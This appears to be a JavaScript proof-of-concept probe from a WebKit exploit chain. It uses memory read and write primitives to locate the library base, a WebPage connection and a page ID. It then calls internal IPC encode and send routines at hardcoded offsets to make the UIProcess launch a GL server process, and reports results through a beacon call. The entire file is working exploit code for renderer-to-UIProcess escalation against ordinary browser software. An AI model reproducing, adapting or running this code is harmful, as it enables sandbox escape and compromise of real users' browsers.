// probe464 — direct WebPageProxy_LaunchOpenGLServerProcess (message 0x9a1).
// probe463 validated the WebPage chain. This probe re-reads it in the SAME
// process, allocates the encoder buffer S, then calls the real sender:
//   0x70b190(S, conn, 0x9a1, pageID, S+8)   // create/encode, sync id out
//   0x70b210(conn, S, 1, 0x100000002)       // send
// Expected: the UIProcess receives 0x9a1 and launches the GL server (new
// process / device-access context). A UIProcess crash/restart is also a signal
// that the message was received.
// Rounds: 0 no-op | 1 sender calls | 2 summary
let base = 0n, conn = 0n, pageID = 0n, wp = 0n, S = 0, ok = 0;
function recon() {
  try {
    const t = native_context.targets;
    base = BigInt.asUintN(64, BigInt(t.ap)) - 0x3145ab0n;
    wp = BigInt.asUintN(64, read64(Number(base + 0x336e268n)));
    conn = BigInt.asUintN(64, read64(Number(wp + 0x20n)));
    const map = BigInt.asUintN(64, read64(Number(wp + 0x78n)));
    let mask = 0;
    try { mask = Number(BigInt.asUintN(32, read64(Number(map - 8n)))) & 0xffff; } catch (e) {}
    const vt = base + 0x31bc320n;
    pageID = 0n;
    for (let i = 0; i <= mask && i < 0x400; i++) {
      try {
        const key = BigInt.asUintN(64, read64(Number(map + BigInt(i * 16))));
        if (key === 0n || key === 0xffffffffffffffffn) continue;
        const val = BigInt.asUintN(64, read64(Number(map + BigInt(i * 16 + 8))));
        if (val < 0x1000n) continue;
        if (BigInt.asUintN(64, read64(Number(val))) === vt) { pageID = key; break; }
      } catch (e) {}
    }
    ok = pageID !== 0n && conn > 0x1000n ? 1 : 0;
    beacon('P464R', `base=0x${base.toString(16)}|conn=0x${conn.toString(16)}|pageID=0x${pageID.toString(16)}|ok=${ok}`);
  } catch (e) { ok = 0; beacon('P464R', `err=${String(e)}`); }
}
function poc_prepare() {
  globalThis.POC_ROUNDS = 3;
  globalThis.PROBE_OUTPUTS = [];
  recon();
  S = malloc(0x240);
  for (let i = 0; i < 0x240; i++) write8(S + i, 0);
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    if (!ok) return [{ address: t.errno_fn, args: [], tag: 'errno' }];
    const encAddr = Number(base) + 0x70b190;
    const sendAddr = Number(base) + 0x70b210;
    return [
      { address: encAddr, args: [S, Number(conn), 0x9a1, Number(pageID), S + 8, 0], tag: 'enc' },
      { address: sendAddr, args: [Number(conn), S, 1, 0x100000002, 0, 0], tag: 'send' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 2) beacon('P464', `ok=${ok}|pageID=0x${pageID.toString(16)}|enc=${n(v[1])}|send=${n(v[2])}`);
  return false;
}
function poc_finish() {}
